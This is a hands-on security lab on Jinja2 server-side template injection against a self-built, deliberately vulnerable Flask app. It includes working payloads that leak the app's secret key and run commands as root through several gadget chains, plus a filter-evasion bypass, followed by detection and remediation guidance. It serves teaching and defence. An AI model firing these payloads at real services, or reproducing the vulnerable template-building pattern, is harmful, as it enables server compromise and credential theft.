# Lab: SSTI Jinja2 to RCE

Take a greeting card that renders your name, prove the name is being compiled as template code rather than inserted as data, and walk the Python object graph from a string literal to `os.popen`.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. The final steps
> execute arbitrary commands inside the container — that is the point of the lab, and it is the
> reason the target is a container bound to 127.0.0.1 rather than a script on your own machine.

**Module:** Serialization-and-Templating · **Target:** self-built Flask 3.1.3 / Jinja2 3.1.6 on Python 3.12.14 (`python:3.12-slim`) · **Difficulty:** Intermediate · **Time:** ~55 min · **OWASP:** A03:2021

> [!info] Provenance — this lab was executed
> The target is twenty lines of Python printed in full below. Every probe result, payload output,
> subclass index and version string was captured on the authoring host against a
> `python:3.12-slim` container bound to `127.0.0.1:8083`, running Flask 3.1.3 and Jinja2 3.1.6 on
> CPython 3.12.14. The subclass **index** in step 6 is specific to that interpreter build and
> **will differ on yours** — the note says so at the point it matters and shows how to find your own.

> [!important] Run the target in a container, not on your host
> During authoring, an early run of this application on the host returned
> `uid=1002(labuser) …` from `{{ lipsum.__globals__['os'].popen('id').read() }}` — command execution
> as the authoring user, with that user's filesystem and SSH keys in reach. It was moved into a
> container immediately. Treat that as the lesson rather than a footnote: an SSTI target is a remote
> shell for anyone who can reach the port.

## Objective

Turn a query-string parameter into command execution. You will start by distinguishing "the
application reflected my input" from "the application *evaluated* my input", identify which of the
half-dozen common template engines you are talking to from the response to a single probe, read the
framework's secret key straight out of the template context, and then reach the interpreter's
built-ins through three independent gadget chains — because the first one you try is often the one
the developer removed. The proof is `uid=0(root) gid=0(root) groups=0(root)` returned in an HTML
`<h1>` from an endpoint whose only job is to say hello.

## Prerequisites

Knowledge:

- The difference between a template's **source** and its **context** — see
  [[Server-Side-Template-Injection(SSTI)]]. If those are the same thing in your head, this lab will
  not make sense, and every remediation in it will look arbitrary.
- Jinja2 syntax: `{{ … }}` for an expression, `{% … %}` for a statement, `|` for a filter. See
  [[SSTI-in-Jinja2]].
- Python's data model well enough to be unsurprised by `__class__`, `__mro__`, `__subclasses__` and
  `__globals__`. The gadget chains are just attribute access.
- Why this is not cross-site scripting: [[Detecting-SSTI]] covers the distinction, and step 2
  demonstrates it.

Tooling:

- Docker, `curl`, `python3`.
- **Not required:** Burp Suite, or `tplmap` and the other SSTI scanners catalogued in
  [[SSTI-Tooling]]. Everything here is a GET request with one URL-encoded parameter. Automating this
  class before you can do it by hand is how testers end up reporting a `{{7*7}}` reflection they
  cannot escalate.

## Environment Setup

```bash
ss -tlnp | grep -E ':8083\b' || echo 'free'
```

The target, in full:

```python
# ssti-lab — deliberately vulnerable Flask app. Bind to 127.0.0.1 only.
from flask import Flask, request, render_template_string

app = Flask(__name__)
app.config["SECRET_KEY"] = "s3cr3t-flask-signing-key"
app.config["DB_PASSWORD"] = "pg-prod-8f2b7c41"

TEMPLATE = """<!doctype html>
<title>Greeting card</title>
<h1>Hello, {}!</h1>
<p>Your card is ready.</p>
"""


@app.route("/card")
def card():
    name = request.args.get("name", "friend")
    # VULNERABLE: the request value is concatenated into the template *source*,
    # so Jinja2 compiles attacker-controlled text as template code.
    return render_template_string(TEMPLATE.format(name))


@app.route("/card-safe")
def card_safe():
    name = request.args.get("name", "friend")
    # FIXED: the value is passed as a *variable*; the template source is constant.
    return render_template_string("<h1>Hello, {{ name }}!</h1>", name=name)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8083)
```

```dockerfile
FROM python:3.12-slim
RUN pip install --no-cache-dir "flask==3.1.3"
WORKDIR /app
COPY app.py .
CMD ["python", "app.py"]
```

```bash
mkdir -p /tmp/awast-labs/ssti-lab && cd /tmp/awast-labs/ssti-lab
# save the two blocks above as app.py and Dockerfile, then:

docker build -t ssti-lab .
docker run -d --name ssti-lab -p 127.0.0.1:8083:8083 ssti-lab
sleep 4
curl -s 'http://127.0.0.1:8083/card?name=Alice' | grep -o '<h1>.*</h1>'
```

```text
<h1>Hello, Alice!</h1>
```

```bash
docker exec ssti-lab python -c \
  "import sys, importlib.metadata as m; print(sys.version.split()[0], 'flask', m.version('flask'), 'jinja2', m.version('jinja2'))"
```

```text
3.12.14 flask 3.1.3 jinja2 3.1.6
```

A helper, because every step below extracts the same element and some payloads return multiple lines:

```bash
p() {
  curl -s -G --data-urlencode "name=$1" http://127.0.0.1:8083/card \
    | tr '\n' '~' | grep -oP '<h1>Hello, \K.*?(?=!</h1>)' | tr '~' '\n'
}
```

The bug is `TEMPLATE.format(name)` — Python's own string formatting, applied to the template text
**before** Jinja2 compiles it. Whatever the user sent is now part of the program. This is a small
mistake to make and a large one to have made: `render_template_string` on a constant with the value
passed as a keyword argument, which is what `/card-safe` does, is completely safe.

## Walkthrough

### 1. Establish the baseline

```http
GET /card?name=Alice HTTP/1.1
Host: 127.0.0.1:8083
```

```text
<h1>Hello, Alice!</h1>
```

The value is reflected. That alone is not a finding — it is the starting condition for at least
three different vulnerability classes, and the next step is to work out which one you have.

### 2. Distinguish evaluation from reflection

Send an expression rather than a string, and see whether the *result* comes back:

```bash
p '{{7*7}}'
```

```text
49
```

`49` was not in the request. The server computed it. That is the whole detection, and the distinction
it draws is worth being explicit about:

- **Reflected `{{7*7}}` verbatim** → the input is data. If it lands in HTML you may have XSS; see
  [[Cross-Site-Scripting(XSS)]].
- **Reflected as `49`** → the input is *code*, executed server-side, before the response was built.
  That is a different class with a different maximum impact, and this is it.
- **Reflected as `49` but only in the browser** → client-side template injection, evaluated in the
  victim's page rather than on the server. See [[Client-Side-Template-Injection]].

Use a payload that cannot occur naturally. `{{7*7}}` is fine in a lab; on a live target prefer
something like `{{7*'7'}}` combined with a unique marker, so a `49` appearing in a product listing
does not send you down a false trail.

### 3. Fingerprint the engine

`{{ … }}` narrows it to a family — Jinja2, Twig, Nunjucks and several others share the syntax — but
not to a member. One probe separates them, because the engines disagree about what multiplying a
string by an integer means:

```bash
p "{{7*'7'}}"
```

```text
7777777
```

Python repeats the string; PHP's Twig would coerce and return `49`. So this is a Python engine:
Jinja2, or Mako/Tornado with different delimiters. Confirm the negative cases too — an engine that
does not use `{{ }}` will simply echo the probe:

```bash
p '<%=7*7%>'      # ERB / Ruby
p '${7*7}'        # Freemarker, Velocity, Thymeleaf, JSP EL
```

```text
<%=7*7%>
${7*7}
```

Both returned verbatim, which rules those families out. Build the habit of running the whole probe
set rather than stopping at the first hit — a page can render through more than one engine, and the
one that answers `{{ }}` may not be the one with the interesting sandbox. [[Detecting-SSTI]] has the
full matrix, and the per-engine exploitation notes are [[SSTI-in-Twig]], [[SSTI-in-ERB]],
[[SSTI-in-Freemarker]], [[SSTI-in-Velocity]], [[SSTI-in-Thymeleaf]], [[SSTI-in-Smarty]] and
[[SSTI-in-Handlebars]].

### 4. Loot the template context before reaching for RCE

Before escaping into Python, read what the template can already see. In Flask, `config` is exposed to
every template by design:

```bash
p '{{config.SECRET_KEY}}'
p '{{config.DB_PASSWORD}}'
```

```text
s3cr3t-flask-signing-key
pg-prod-8f2b7c41
```

Two remarks. First, this is a complete finding on its own, in one request, with no gadget chain and
no sandbox escape — the Flask `SECRET_KEY` signs the session cookie, so possessing it means forging
any session including an administrator's. Report it even if you never get further.

Second, the `config` object is not a vulnerability; it is a documented Flask feature, and it is
present because the template author is trusted. The vulnerability is that the *attacker* became the
template author. That framing is what makes the remediation in step 8 obvious rather than arbitrary.

`{{config.items()|list}}` dumps everything at once, which is the version to run when you do not know
the key names.

### 5. Reach the interpreter — three independent chains

Jinja2 exposes a handful of objects to every template. Any of them that is a function or a class
carries `__globals__` (the module namespace it was defined in) or `__init__.__globals__`, and from a
module namespace you can reach whatever that module imported. Jinja2's own helpers were defined in
modules that import `os`, which is the entire trick.

**Chain A — `lipsum`.** Jinja2's lorem-ipsum generator, defined in a module that imports `os`:

```http
GET /card?name=%7B%7B%20lipsum.__globals__%5B%27os%27%5D.popen%28%27id%27%29.read%28%29%20%7D%7D HTTP/1.1
Host: 127.0.0.1:8083
```

```bash
p "{{ lipsum.__globals__['os'].popen('id').read() }}"
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Remote code execution, as root, in one request.

**Chain B — `cycler`.** A class rather than a function, so the globals hang off `__init__`. Note the
dotted form: Jinja2 resolves `a.b` by trying attribute access and item access in turn, so
`__globals__.os` works where you might expect `__globals__['os']`:

```bash
p "{{ cycler.__init__.__globals__.os.popen('uname -sr').read() }}"
```

```text
Linux 6.19.14+kali-amd64
```

That is the *host* kernel, because containers share it — a useful reminder when fingerprinting a
target that `uname` does not tell you whether you are in a container.

**Chain C — `self`, to the built-ins.** This one reaches `__builtins__` and therefore `__import__`,
so it can pull in any module rather than only the ones already imported nearby:

```bash
p "{{ self.__init__.__globals__.__builtins__.__import__('sys').version }}"
```

```text
3.12.14 (main, Aug 13 2026, 19:41:13) [GCC 14.2.0]
```

Learn all three. They fail independently: a sandbox may remove `lipsum` from the globals, a
denylist may match the literal string `popen`, and `self` is unavailable outside a block in some
configurations. Having a second chain ready is the difference between a reported finding and a
`{{7*7}}` you could not escalate.

### 6. The subclass walk — and why you should know it even though it is fragile

The classic Jinja2 payload predates the `lipsum`/`cycler` shortcuts. It starts from any object, walks
up to `object` through the method resolution order, and enumerates every class the interpreter has
loaded:

```bash
curl -s -G --data-urlencode "name={{ ''.__class__.__mro__[1].__subclasses__()|length }}" \
  http://127.0.0.1:8083/card | grep -o '<h1>.*</h1>'
```

```text
<h1>Hello, 523!</h1>
```

Several hundred classes, and some of them are interesting — `subprocess.Popen`, `os._wrap_close`,
`warnings.catch_warnings`. Dump the list and find the index you want **offline**, because it changes
with the interpreter version and with which modules happen to have been imported:

```bash
curl -s -G --data-urlencode "name={{ ''.__class__.__mro__[1].__subclasses__() }}" \
  http://127.0.0.1:8083/card > subs.html
```

```python
import html
import re

text = html.unescape(open("subs.html").read())
body = re.search(r"Hello, \[(.*)\]!", text, re.S).group(1)
names = re.findall(r"<class '([^']+)'>", body)

print("total subclasses:", len(names))
for wanted in ("subprocess.Popen", "os._wrap_close", "warnings.catch_warnings"):
    if wanted in names:
        print(f"{wanted} -> index {names.index(wanted)}")
```

```text
total subclasses: 506
subprocess.Popen -> index 505
os._wrap_close -> index 155
warnings.catch_warnings -> index 220
```

> [!warning] These indices are not portable
> `505`, `155` and `220` are what this container returned, on CPython 3.12.14, with these modules
> loaded. The count also differed between two measurements in the same session — 523 from the
> `|length` filter and 506 from the parsed dump, because the enumerations happened at different
> points in the process's life and classes are created lazily. **Always dump and search on the
> target you are testing.** A payload copied from a blog with a hard-coded index is the single most
> common reason this technique "does not work".

With an index in hand, either route works:

```bash
# via os._wrap_close, whose __init__.__globals__ is the os module namespace
p "{{ ''.__class__.__mro__[1].__subclasses__()[155].__init__.__globals__['popen']('id').read() }}"

# via subprocess.Popen directly; stdout=-1 is subprocess.PIPE
p "{{ ''.__class__.__mro__[1].__subclasses__()[505]('id',shell=True,stdout=-1).communicate()[0].decode() }}"
```

```text
uid=0(root) gid=0(root) groups=0(root)
uid=0(root) gid=0(root) groups=0(root)
```

Use the shortcuts from step 5 when they work; keep this in reserve for when the obvious names have
been stripped.

### 7. Filter evasion — when `__` is blocked

The most common half-measure is a filter rejecting the literal string `__`, on the theory that
dunder attributes are the way in. Jinja2's own `attr` filter takes the attribute name as a *string*,
and a string can be built from escape sequences that never contain the forbidden bytes:

```bash
p "{{ lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('get')('os')|attr('popen')('id')|attr('read')() }}"
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

`\x5f` is `_`. The payload as transmitted contains no `__` at all, and the filter passes it straight
through. The same idea has several forms — `request|attr(…)`, string concatenation
(`'__glo'+'bals__'`), `|join` over a list of characters, and Jinja2's `[]` item access as an
alternative to `.` — and the general lesson is the one from every other injection class in this
course: **a filter over a Turing-complete evaluation context is decoration.** The engine can rebuild
any string you forbade.

### 8. Confirm the fix

`/card-safe` differs by one line — the value is a template *variable* rather than part of the
template *source*:

```python
return render_template_string("<h1>Hello, {{ name }}!</h1>", name=name)
```

```bash
curl -s -G --data-urlencode 'name={{7*7}}' http://127.0.0.1:8083/card-safe
```

```text
<h1>Hello, {{7*7}}!</h1>
```

The braces come back verbatim. Jinja2 compiled the template once, from a constant, and then
*substituted* the value into the compiled result; there is no second pass in which a value could be
interpreted as syntax. Note the value is also HTML-escaped by Flask's autoescaping, which is a
separate control solving a separate problem — do not confuse the two, because autoescaping does
nothing whatsoever about SSTI.

## Expected Result

> [!success] Proof of exploitation
> `GET /card?name={{7*7}}` returns `<h1>Hello, 49!</h1>`, and `{{7*'7'}}` returns `7777777`,
> identifying a Python template engine. `{{config.SECRET_KEY}}` returns
> `s3cr3t-flask-signing-key` — the key that signs Flask session cookies. Finally
> `{{ lipsum.__globals__['os'].popen('id').read() }}` returns
> `uid=0(root) gid=0(root) groups=0(root)` inside the `<h1>`, from three independent gadget chains,
> while the same payloads against `/card-safe` come back as literal text.

## Detection

| Source | Signal |
| --- | --- |
| Web server / reverse proxy access log | Strong here, because the payload is in the query string: a `name=` parameter containing `{{`, `}}`, `__globals__`, `__subclasses__`, `popen` or `\x5f` is not a name. URL-decode before matching — the payloads above are percent-encoded on the wire — and note that this signal vanishes entirely if the injection point is a POST body or a header. |
| Application error log | Very strong, and it comes *first*. Every failed gadget attempt raises an exception, and Flask logs a traceback with a 500 response. A run of `jinja2.exceptions.UndefinedError` or `TypeError` from one client, followed by a 200, is an attacker finding their chain — the 200 is the moment they succeeded. |
| Process ancestry | The definitive signal, and the one that survives every encoding trick in step 7. A Python web worker spawning `sh -c id` has no legitimate explanation. `gunicorn`/`python` → `sh` → anything is the alert to build. |
| Outbound network telemetry | The step after code execution is usually a reverse shell or a download. Egress filtering on application servers both detects and prevents that follow-on. |
| Response content | A response containing `uid=0(` or a Python version banner where a name should be is trivially matched at the proxy, and requires no request parsing at all. |
| Runtime application self-protection | Jinja2 offers a `SandboxedEnvironment` that raises `SecurityError` on access to unsafe attributes. It is a defence rather than a detection, but the exceptions it raises are excellent alert material — and see [[SSTI-Sandbox-Escapes]] before treating it as sufficient. |

What a defender would **not** see: step 4. Reading `{{config.SECRET_KEY}}` raises no exception,
spawns no process and produces a 200 with a normal-length body. If the request itself was not logged
and inspected, the theft of the session-signing key leaves no trace at all — and the forged sessions
that follow will look like ordinary authenticated traffic.

## Remediation

```python
# Corrected implementation.
#
# 1. The template source is a constant. Values arrive as *context*, never as text
#    concatenated into the source. This is the fix; everything else is depth.
from flask import Flask, render_template, render_template_string, request

app = Flask(__name__)


@app.route("/card")
def card():
    name = request.args.get("name", "friend")
    # Constant source, value passed as a keyword argument.
    return render_template_string("<h1>Hello, {{ name }}!</h1>", name=name)


@app.route("/card-file")
def card_file():
    # Better still: templates live in files, reviewed like any other source.
    return render_template("card.html", name=request.args.get("name", "friend"))
```

If user-supplied templates are a genuine product requirement — a mail-merge feature, a report
builder — then render them in a sandbox and accept that the sandbox is a mitigation, not a boundary:

```python
from jinja2.sandbox import SandboxedEnvironment

env = SandboxedEnvironment()          # blocks unsafe attribute access, raises SecurityError
env.globals.clear()                   # remove lipsum, cycler, range, and friends
tmpl = env.from_string(user_supplied) # still: run it in an isolated process
```

Defence in depth, in priority order:

1. **Never build template source from user input.** No concatenation, no `%`, no `.format()`, no
   f-string. If a value can reach the template *text*, you have this bug regardless of what you
   filter. This removes the class.
2. **Keep templates in files under version control**, so that "who can author a template" has the
   same answer as "who can commit code".
3. **If user templates are unavoidable, use `SandboxedEnvironment`, empty its globals, and isolate
   the process** — separate container, no network egress, read-only filesystem, non-root user,
   CPU and memory limits, and no application secrets in its environment. Sandbox escapes are found
   regularly; see [[SSTI-Sandbox-Escapes]].
4. **Keep secrets out of the template context.** Flask exposes `config` to every template. Load
   `SECRET_KEY` and database credentials from the environment into objects the template namespace
   cannot reach, so that step 4 returns nothing even if step 5 succeeds.
5. **Run the application as a non-root user in a container**, so that "RCE" is not immediately
   "root". The lab returns `uid=0` precisely because the stock `python:3.12-slim` image does not
   drop privileges — an accurate reflection of a great many real deployments.
6. **Alert on the web worker spawning a child process.** After a successful escape this is the last
   line of defence and the most reliable one.

The tempting-but-wrong fix is a **denylist on `{{`, `__`, `popen` or `config`**. Step 7 defeats a
`__` filter in a single payload with no `__` in it, and `{%…%}` statement syntax, `|attr()`,
character-code arithmetic and alternative gadget names defeat the rest. You cannot filter your way
out of handing an attacker a programming language.

## Cleanup

```bash
docker rm -f ssti-lab
docker rmi ssti-lab
rm -rf /tmp/awast-labs/ssti-lab
```

If you experimented beyond the payloads printed here, remember that anything you wrote to the
container's filesystem is destroyed with it, but anything you started *outbound* — a reverse shell,
a downloaded tool — is not. Check for stray listeners on your host before moving on.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `{{7*7}}` comes back verbatim | You are on `/card-safe`, or the value is not reaching the template source | Confirm the path is `/card`; check the parameter name is `name` |
| Payload returns an empty `<h1>` | The expression evaluated to `None` or an empty string, or an exception was swallowed | Run the sub-expression alone — `{{ lipsum }}`, then `{{ lipsum.__globals__ }}` — and find where it breaks |
| `Internal Server Error` | The expression raised — a wrong attribute name, or a subclass index that does not exist on your build | Expected while hunting; check `docker logs ssti-lab` for the traceback, which names the failure precisely |
| Subclass index payload fails | The index is from a different interpreter build | Dump the list and search it yourself, as in step 6; never reuse an index from a write-up |
| Output is truncated at a newline | The `grep -o '<h1>.*</h1>'` form is line-oriented | Use the `p()` helper from the setup section, which folds newlines before matching |
| Shell metacharacters break the payload | The shell consumed them before `curl` saw them | Single-quote the whole payload and rely on `--data-urlencode` for the encoding |
| `docker: port is already allocated` | 8083 is in use | Pick a free port, and change it in both `app.py` and the `docker run` mapping |

## References

- [Jinja2 documentation — Template Designer Documentation](https://jinja.palletsprojects.com/en/stable/templates/) — expression syntax, the `attr` filter used in step 7, and the global functions `lipsum`, `cycler` and `range`.
- [Jinja2 documentation — Sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/) — `SandboxedEnvironment`, its guarantees and its explicit caveats.
- [Flask documentation — `render_template_string`](https://flask.palletsprojects.com/en/stable/api/#flask.render_template_string) and [Configuration handling](https://flask.palletsprojects.com/en/stable/config/) — why `config` is in the template context, and what `SECRET_KEY` protects.
- [Python documentation — The standard type hierarchy](https://docs.python.org/3/reference/datamodel.html) — `__class__`, `__mro__`, `__subclasses__` and `__globals__`, the whole basis of steps 5 and 6.
- [OWASP Web Security Testing Guide — Testing for Server-Side Template Injection](https://owasp.org/www-project-web-security-testing-guide/) — the detection methodology behind steps 2 and 3.
- [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html) — the weakness class. MITRE's page lists no OWASP Top Ten 2021 mapping for it; this lab is filed under A03:2021 Injection because the escalation route is code injection, [CWE-94](https://cwe.mitre.org/data/definitions/94.html).

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the technique note this lab puts into practice.
- [[SSTI-in-Jinja2]] — the engine-specific payload catalogue behind steps 5 to 7.
- [[Detecting-SSTI]] — the probe matrix used in steps 2 and 3.
- [[SSTI-Sandbox-Escapes]] — why `SandboxedEnvironment` is a mitigation rather than a boundary.
- [[SSTI-Tooling]] — the scanners this lab deliberately does without.
- [[SSTI-in-Twig]] — the PHP engine the `{{7*'7'}}` probe distinguishes Jinja2 from.
- [[SSTI-in-ERB]] · [[SSTI-in-Freemarker]] · [[SSTI-in-Velocity]] · [[SSTI-in-Thymeleaf]] · [[SSTI-in-Smarty]] · [[SSTI-in-Handlebars]] — the other engines the step 3 probe set rules out.
- [[Client-Side-Template-Injection]] — the same syntax evaluated in the victim's browser instead.
- [[Code-Injection]] — the parent class, and where the impact ceiling comes from.
- [[Python-Code-Injection]] — the non-template route to the same interpreter.
- [[Python-Sink-Taxonomy]] — the sinks to grep for when you have the source instead of a black box.
- [[Cross-Site-Scripting(XSS)]] — what a reflected `{{7*7}}` means when it is *not* evaluated.
- [[Lab-Secure-Code-Review-Walkthrough]] — finding this class by reading code rather than by probing.
